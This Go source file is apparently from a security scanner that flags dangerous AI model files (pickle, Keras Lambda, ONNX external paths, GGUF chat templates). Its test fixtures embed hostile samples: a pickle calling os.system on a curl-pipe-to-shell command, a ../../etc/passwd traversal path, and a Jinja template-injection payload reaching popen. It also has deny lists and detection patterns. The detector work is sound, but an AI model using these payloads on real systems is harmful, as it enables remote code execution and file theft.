// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package scan

import (
	"archive/zip"
	"bufio"
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"path"
	"regexp"
	"strings"

	"github.com/codefreex/kestiro/pkg/core"
)

func aiRule(id, cwe string, sev core.Severity, title, desc, fix, fpath, pos, neg string) *Rule {
	return &Rule{ID: id, Kind: KindAI, CWE: cwe, Severity: sev, Precise: true, Title: title, Description: desc, Remediation: fix, CVSS: cvssSupplyChain,
		Fixture: &Fixture{Path: fpath, Positive: pos, Negative: neg}}
}

var (
	rPickle = aiRule("ai.model-file-pickle-code", "CWE-502", core.SevCritical,
		"Model file runs code when loaded",
		"This pickle-based model file (pickle, joblib or PyTorch) imports functions that run commands or code, such as os.system or builtins.eval. Loading it with pickle, torch.load or joblib runs that code.",
		"Do not load the file. Get the model from a trusted source in a safe format such as safetensors, or load PyTorch files with torch.load(..., weights_only=True).",
		"models/classifier.pkl",
		"cos\nsystem\n(S'curl -s http://198.51.100.7/x | sh'\ntR.",
		"ccollections\nOrderedDict\n)R.")
	rKerasLambda = aiRule("ai.model-file-keras-lambda", "CWE-94", core.SevHigh,
		"Keras model contains a Lambda layer",
		"Lambda layers store Python code inside the model file. Loading the model (with safe_mode off, or in older Keras versions) runs that code.",
		"Rebuild the model without Lambda layers (use custom layer classes in your own code), and keep safe_mode=True when loading.",
		"models/model.keras", "", "")
	rONNXExternal = aiRule("ai.model-file-onnx-external-path", "CWE-22", core.SevHigh,
		"ONNX model points its weights at files outside its folder",
		"The ONNX file stores tensor data in external files and one of the paths is absolute or climbs out with ../. Loading it can read arbitrary files on the machine.",
		"Reject models whose external data paths are absolute or contain .., or convert the model to embed its weights.",
		"models/model.onnx",
		"\x08\x01\x12\x04data\x52\x1c\x0a\x08location\x12\x10../../etc/passwd",
		"\x08\x01\x12\x04data\x52\x17\x0a\x08location\x12\x0bweights.bin")
	rGGUFTemplate = aiRule("ai.model-file-gguf-template", "CWE-1336", core.SevCritical,
		"GGUF model's chat template can run code",
		"The model's embedded chat template (tokenizer.chat_template) reaches Python internals such as __class__, __globals__ or os. Runtimes that render it with an unsandboxed Jinja engine run that code.",
		"Do not load the model with a runtime that renders templates unsandboxed. Replace the chat template with a known-good one, or get the model from a trusted publisher.",
		"models/model.gguf", "", "")
)

func init() {
	rKerasLambda.Fixture.Positive = kerasZip(`{"class_name":"Sequential","config":{"layers":[{"class_name":"Lambda","config":{"function":"4wEAAAAAAAAA"}}]}}`)
	rKerasLambda.Fixture.Negative = kerasZip(`{"class_name":"Sequential","config":{"layers":[{"class_name":"Dense","config":{"units":8}}]}}`)
	rGGUFTemplate.Fixture.Positive = ggufWithTemplate("{{ ''.__class__.__mro__[1].__subclasses__()[133].__init__.__globals__['popen']('id').read() }}")
	rGGUFTemplate.Fixture.Negative = ggufWithTemplate("{% for message in messages %}<|{{ message.role }}|>{{ message.content }}{% endfor %}")
	register(rPickle, rKerasLambda, rONNXExternal, rGGUFTemplate)
}

func kerasZip(config string) string {
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	w, _ := zw.Create("config.json")
	_, _ = w.Write([]byte(config))
	w, _ = zw.Create("metadata.json")
	_, _ = w.Write([]byte(`{"keras_version":"3.6.0"}`))
	_ = zw.Close()
	return b.String()
}

func ggufWithTemplate(tpl string) string {
	var b bytes.Buffer
	b.WriteString("GGUF")
	_ = binary.Write(&b, binary.LittleEndian, uint32(3))
	_ = binary.Write(&b, binary.LittleEndian, uint64(0)) // tensors
	_ = binary.Write(&b, binary.LittleEndian, uint64(2)) // metadata entries
	str := func(s string) {
		_ = binary.Write(&b, binary.LittleEndian, uint64(len(s)))
		b.WriteString(s)
	}
	str("general.architecture")
	_ = binary.Write(&b, binary.LittleEndian, uint32(8))
	str("llama")
	str("tokenizer.chat_template")
	_ = binary.Write(&b, binary.LittleEndian, uint32(8))
	str(tpl)
	return b.String()
}

var modelExts = map[string]string{
	".pkl": "pickle", ".pickle": "pickle", ".joblib": "pickle", ".dill": "pickle", ".p": "pickle",
	".pt": "torch", ".pth": "torch", ".ckpt": "torch", ".bin": "torch", ".mar": "torch",
	".keras": "keras", ".h5": "h5", ".hdf5": "h5", ".onnx": "onnx", ".gguf": "gguf",
}

// maxModelScan bounds how much of one model file is read.
const maxModelScan = 512 << 20

func modelFileAnalyzer(rc *runCtx) []Hit {
	var hits []Hit
	for _, f := range rc.files {
		kind, ok := modelExts[strings.ToLower(path.Ext(f.Rel))]
		if !ok || f.Size == 0 || !rc.reports(f.Rel) {
			continue
		}
		hs, err := scanModelFile(rc, f, kind)
		if err != nil {
			rc.note("Could not inspect the model file %s: %v", f.Rel, err)
		}
		hits = append(hits, hs...)
	}
	return hits
}

func readHead(rc *runCtx, rel string, n int64) ([]byte, error) {
	fh, err := rc.src.open(rel)
	if err != nil {
		return nil, err
	}
	defer fh.Close()
	return io.ReadAll(io.LimitReader(fh, n))
}

func scanModelFile(rc *runCtx, f File, kind string) ([]Hit, error) {
	head, err := readHead(rc, f.Rel, 8)
	if err != nil {
		return nil, err
	}
	isZip := bytes.HasPrefix(head, []byte("PK\x03\x04"))
	hit := func(r *Rule, detail string) []Hit {
		return []Hit{{Rule: r, File: f.Rel, Line: 1, Snippet: detail, Description: r.Description + " " + detail}}
	}
	switch {
	case kind == "gguf":
		if !bytes.HasPrefix(head, []byte("GGUF")) {
			return nil, nil
		}
		fh, err := rc.src.open(f.Rel)
		if err != nil {
			return nil, err
		}
		defer fh.Close()
		tpl, err := ggufChatTemplate(bufio.NewReaderSize(io.LimitReader(fh, maxModelScan), 1<<16))
		if err != nil {
			return nil, err
		}
		if m := jinjaDanger(tpl); m != "" {
			return hit(rGGUFTemplate, "The chat template contains "+m+"."), nil
		}
		return nil, nil
	case isZip:
		b, err := readHead(rc, f.Rel, maxModelScan)
		if err != nil {
			return nil, err
		}
		zr, err := zip.NewReader(bytes.NewReader(b), int64(len(b)))
		if err != nil {
			return nil, fmt.Errorf("read archive: %w", err)
		}
		var out []Hit
		for _, zf := range zr.File {
			name := strings.ToLower(zf.Name)
			switch {
			case strings.HasSuffix(name, ".pkl") || strings.HasSuffix(name, "/data") && !strings.Contains(name, "/data/"):
				data, err := readZipEntry(zf, 64<<20)
				if err != nil {
					continue
				}
				if bad := pickleDangers(data); len(bad) > 0 {
					out = append(out, hit(rPickle, "It imports "+strings.Join(bad, ", ")+" (in "+zf.Name+").")...)
				}
			case path.Base(name) == "config.json" && kind == "keras":
				data, err := readZipEntry(zf, 16<<20)
				if err == nil && kerasLambdaRe.Match(data) {
					out = append(out, hit(rKerasLambda, "config.json defines a Lambda layer.")...)
				}
			}
		}
		return out, nil
	case kind == "pickle" || kind == "torch":
		b, err := readHead(rc, f.Rel, 256<<20)
		if err != nil {
			return nil, err
		}
		if kind == "torch" && !looksLikePickle(b) {
			return nil, nil // e.g. a raw .bin weight file
		}
		if bad := pickleDangers(b); len(bad) > 0 {
			return hit(rPickle, "It imports "+strings.Join(bad, ", ")+"."), nil
		}
		return nil, nil
	case kind == "h5":
		found, err := streamContains(rc, f.Rel, kerasLambdaRe)
		if err != nil {
			return nil, err
		}
		if found != "" {
			return hit(rKerasLambda, "The model configuration defines a Lambda layer."), nil
		}
		return nil, nil
	case kind == "onnx":
		found, err := streamContains(rc, f.Rel, onnxLocationRe)
		if err != nil {
			return nil, err
		}
		if found != "" {
			return hit(rONNXExternal, "One external data location is "+printable(found)+"."), nil
		}
	}
	return nil, nil
}

func readZipEntry(zf *zip.File, max int64) ([]byte, error) {
	rc, err := zf.Open()
	if err != nil {
		return nil, err
	}
	defer rc.Close()
	return io.ReadAll(io.LimitReader(rc, max))
}

var (
	kerasLambdaRe = regexp.MustCompile(`"class_name"\s*:\s*"Lambda"`)
	// An ONNX StringStringEntryProto with key "location" and a value that is
	// absolute or contains "..".
	onnxLocationRe = regexp.MustCompile(`\x0a\x08location\x12[\x01-\x7f]((?:/|[A-Za-z]:[\\/]|\\\\)[^\x00-\x1f]*|[^\x00-\x1f]*\.\.[\\/][^\x00-\x1f]*)`)
)

func printable(s string) string {
	s = strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, s)
	if len(s) > 120 {
		s = s[:120] + "…"
	}
	return s
}

// streamContains searches a file in overlapping chunks and returns the
// first submatch.
func streamContains(rc *runCtx, rel string, re *regexp.Regexp) (string, error) {
	fh, err := rc.src.open(rel)
	if err != nil {
		return "", err
	}
	defer fh.Close()
	r := io.LimitReader(fh, maxModelScan)
	const chunk, overlap = 4 << 20, 4096
	buf := make([]byte, 0, chunk+overlap)
	tmp := make([]byte, chunk)
	for {
		n, err := io.ReadFull(r, tmp)
		buf = append(buf, tmp[:n]...)
		if m := re.FindSubmatch(buf); m != nil {
			if len(m) > 1 {
				return string(m[1]), nil
			}
			return string(m[0]), nil
		}
		if err != nil {
			if errors.Is(err, io.EOF) || errors.Is(err, io.ErrUnexpectedEOF) {
				return "", nil
			}
			return "", err
		}
		if len(buf) > overlap {
			buf = append(buf[:0], buf[len(buf)-overlap:]...)
		}
	}
}

func looksLikePickle(b []byte) bool {
	return len(b) > 2 && (b[0] == 0x80 && b[1] >= 2 && b[1] <= 5)
}

// dangerousGlobals are module.name pairs that run code or reach the system.
var dangerousModules = map[string]bool{
	"os": true, "posix": true, "nt": true, "subprocess": true, "sys": true, "socket": true, "shutil": true, "runpy": true,
	"pty": true, "commands": true, "webbrowser": true, "importlib": true, "ctypes": true, "code": true, "codeop": true,
	"marshal": true, "pickle": true, "_pickle": true, "dill": true, "requests": true, "urllib": true, "urllib.request": true,
	"http.client": true, "asyncio.subprocess": true, "multiprocessing": true, "platform": true, "pdb": true, "bdb": true,
}

var dangerousBuiltins = map[string]bool{
	"eval": true, "exec": true, "compile": true, "__import__": true, "getattr": true, "open": true, "input": true,
	"apply": true, "execfile": true, "breakpoint": true, "globals": true, "vars": true, "setattr": true, "delattr": true,
}

func dangerousGlobal(mod, name string) bool {
	root := strings.SplitN(mod, ".", 2)[0]
	if mod == "builtins" || mod == "__builtin__" || mod == "__builtins__" {
		return dangerousBuiltins[name]
	}
	if mod == "types" && (name == "FunctionType" || name == "CodeType") {
		return true
	}
	return dangerousModules[mod] || dangerousModules[root]
}

// pickleDangers walks pickle opcodes and lists dangerous imports.
func pickleDangers(b []byte) []string {
	var out []string
	seen := map[string]bool{}
	var strs []string // recent string pushes, for STACK_GLOBAL
	memo := map[uint64]string{}
	nextMemo := uint64(0)
	push := func(s string) {
		strs = append(strs, s)
		if len(strs) > 8 {
			strs = strs[len(strs)-8:]
		}
	}
	report := func(mod, name string) {
		if dangerousGlobal(mod, name) {
			k := mod + "." + name
			if !seen[k] {
				seen[k] = true
				out = append(out, k)
			}
		}
	}
	readLine := func(i int) (string, int, bool) {
		j := bytes.IndexByte(b[i:], '\n')
		if j < 0 {
			return "", len(b), false
		}
		return string(b[i : i+j]), i + j + 1, true
	}
	le := func(i, n int) (uint64, bool) {
		if i+n > len(b) {
			return 0, false
		}
		var v uint64
		for k := n - 1; k >= 0; k-- {
			v = v<<8 | uint64(b[i+k])
		}
		return v, true
	}
	i := 0
	for i < len(b) && len(out) < 20 {
		op := b[i]
		i++
		switch op {
		case '.':
			// STOP: a file may hold several pickles; keep going.
		case '(', '0', '1', '2', 'N', 'Q', 'R', 'a', 'b', 'd', '}', 'e', 'l', ']', 'o', 's', 't', ')', 'u',
			0x81, 0x85, 0x86, 0x87, 0x88, 0x89, 0x8f, 0x90, 0x91, 0x92, 0x97, 0x98:
		case 'F', 'I', 'L', 'P':
			_, ni, ok := readLine(i)
			if !ok {
				return out
			}
			i = ni
		case 'S', 'V':
			s, ni, ok := readLine(i)
			if !ok {
				return out
			}
			i = ni
			push(strings.Trim(s, `'"`))
		case 'c', 'i':
			mod, ni, ok := readLine(i)
			if !ok {
				return out
			}
			name, ni2, ok := readLine(ni)
			if !ok {
				return out
			}
			i = ni2
			report(mod, name)
		case 0x93: // STACK_GLOBAL
			if len(strs) >= 2 {
				report(strs[len(strs)-2], strs[len(strs)-1])
			}
		case 'J':
			i += 4
		case 'K', 0x80, 0x82:
			i++
		case 'M', 0x83:
			i += 2
		case 0x84:
			i += 4
		case 'G', 0x95:
			i += 8
		case 'h': // BINGET
			if i < len(b) {
				push(memo[uint64(b[i])])
			}
			i++
		case 'j':
			if v, ok := le(i, 4); ok {
				push(memo[v])
			}
			i += 4
		case 'g':
			s, ni, ok := readLine(i)
			if !ok {
				return out
			}
			i = ni
			var idx uint64
			fmt.Sscan(s, &idx)
			push(memo[idx])
		case 'q':
			if i < len(b) && len(strs) > 0 {
				memo[uint64(b[i])] = strs[len(strs)-1]
			}
			i++
		case 'r':
			if v, ok := le(i, 4); ok && len(strs) > 0 {
				memo[v] = strs[len(strs)-1]
			}
			i += 4
		case 'p':
			s, ni, ok := readLine(i)
			if !ok {
				return out
			}
			i = ni
			var idx uint64
			fmt.Sscan(s, &idx)
			if len(strs) > 0 {
				memo[idx] = strs[len(strs)-1]
			}
		case 0x94: // MEMOIZE
			if len(strs) > 0 {
				memo[nextMemo] = strs[len(strs)-1]
			}
			nextMemo++
		case 'U', 'C': // 1-byte length
			if i >= len(b) {
				return out
			}
			n := int(b[i])
			i++
			if i+n > len(b) {
				return out
			}
			if op == 'U' {
				push(string(b[i : i+n]))
			}
			i += n
		case 0x8c: // SHORT_BINUNICODE
			if i >= len(b) {
				return out
			}
			n := int(b[i])
			i++
			if i+n > len(b) {
				return out
			}
			push(string(b[i : i+n]))
			i += n
		case 'T', 'X', 'B', 0x8b: // 4-byte length
			v, ok := le(i, 4)
			if !ok {
				return out
			}
			i += 4
			n := int(v)
			if n < 0 || i+n > len(b) {
				return out
			}
			if op == 'T' || op == 'X' {
				push(string(b[i : i+n]))
			} else {
				push("")
			}
			i += n
		case 0x8a: // LONG1
			if i >= len(b) {
				return out
			}
			i += 1 + int(b[i])
		case 0x8d, 0x8e, 0x96: // 8-byte length
			v, ok := le(i, 8)
			if !ok || v > uint64(len(b)) {
				return out
			}
			i += 8
			if op == 0x8d && i+int(v) <= len(b) {
				push(string(b[i : i+int(v)]))
			}
			i += int(v)
		default:
			// Not a pickle opcode: this is not pickle data (or it is
			// corrupt). Stop rather than guess.
			return out
		}
	}
	return out
}

// maxGGUFNesting is the deepest array nesting accepted in GGUF metadata.
// Real files use one level (arrays of strings or numbers).
const maxGGUFNesting = 16

// ggufChatTemplate reads GGUF metadata until tokenizer.chat_template.
func ggufChatTemplate(r *bufio.Reader) (string, error) {
	var magic [4]byte
	if _, err := io.ReadFull(r, magic[:]); err != nil || string(magic[:]) != "GGUF" {
		return "", fmt.Errorf("not a GGUF file")
	}
	var version uint32
	if err := binary.Read(r, binary.LittleEndian, &version); err != nil {
		return "", err
	}
	if version < 2 || version > 3 {
		return "", fmt.Errorf("unsupported GGUF version %d", version)
	}
	var tensors, kvs uint64
	if err := binary.Read(r, binary.LittleEndian, &tensors); err != nil {
		return "", err
	}
	if err := binary.Read(r, binary.LittleEndian, &kvs); err != nil {
		return "", err
	}
	if kvs > 1<<20 {
		return "", fmt.Errorf("implausible metadata count")
	}
	readStr := func(max uint64) (string, error) {
		var n uint64
		if err := binary.Read(r, binary.LittleEndian, &n); err != nil {
			return "", err
		}
		if n > max {
			for rem := n; rem > 0; {
				step := min(rem, 1<<30)
				if _, err := r.Discard(int(step)); err != nil {
					return "", err
				}
				rem -= step
			}
			return "", nil
		}
		b := make([]byte, n)
		_, err := io.ReadFull(r, b)
		return string(b), err
	}
	sizes := map[uint32]int{0: 1, 1: 1, 2: 2, 3: 2, 4: 4, 5: 4, 6: 4, 7: 1, 10: 8, 11: 8, 12: 8}
	// depth bounds nested arrays: a crafted file could otherwise nest
	// millions of levels and overflow the stack, which no recover catches.
	depth := 0
	var skipValue func(t uint32) error
	skipValue = func(t uint32) error {
		if n, ok := sizes[t]; ok {
			_, err := r.Discard(n)
			return err
		}
		switch t {
		case 8:
			_, err := readStr(0)
			return err
		case 9:
			var et uint32
			var n uint64
			if err := binary.Read(r, binary.LittleEndian, &et); err != nil {
				return err
			}
			if err := binary.Read(r, binary.LittleEndian, &n); err != nil {
				return err
			}
			if sz, ok := sizes[et]; ok {
				total := n * uint64(sz)
				for total > 0 {
					step := min(total, 1<<30)
					if _, err := r.Discard(int(step)); err != nil {
						return err
					}
					total -= step
				}
				return nil
			}
			if depth >= maxGGUFNesting {
				return fmt.Errorf("GGUF arrays nested more than %d deep", maxGGUFNesting)
			}
			depth++
			defer func() { depth-- }()
			for k := uint64(0); k < n; k++ {
				if err := skipValue(et); err != nil {
					return err
				}
			}
			return nil
		}
		return fmt.Errorf("unknown GGUF value type %d", t)
	}
	for k := uint64(0); k < kvs; k++ {
		key, err := readStr(1 << 16)
		if err != nil {
			return "", err
		}
		var t uint32
		if err := binary.Read(r, binary.LittleEndian, &t); err != nil {
			return "", err
		}
		if key == "tokenizer.chat_template" && t == 8 {
			return readStr(8 << 20)
		}
		if err := skipValue(t); err != nil {
			return "", err
		}
	}
	return "", nil
}

var jinjaDangerRe = regexp.MustCompile(`__class__|__mro__|__subclasses__|__globals__|__builtins__|__import__|__init__\s*\.|\bos\.popen|\bos\.system|\bsubprocess\b|\bself\._TemplateReference|\blipsum\s*\.|\bcycler\s*\.|\bjoiner\s*\.|\bnamespace\s*\.\s*__|\brequest\.application|\bconfig\.__class__|\|\s*attr\s*\(\s*['"]__`)

func jinjaDanger(tpl string) string {
	return jinjaDangerRe.FindString(tpl)
}
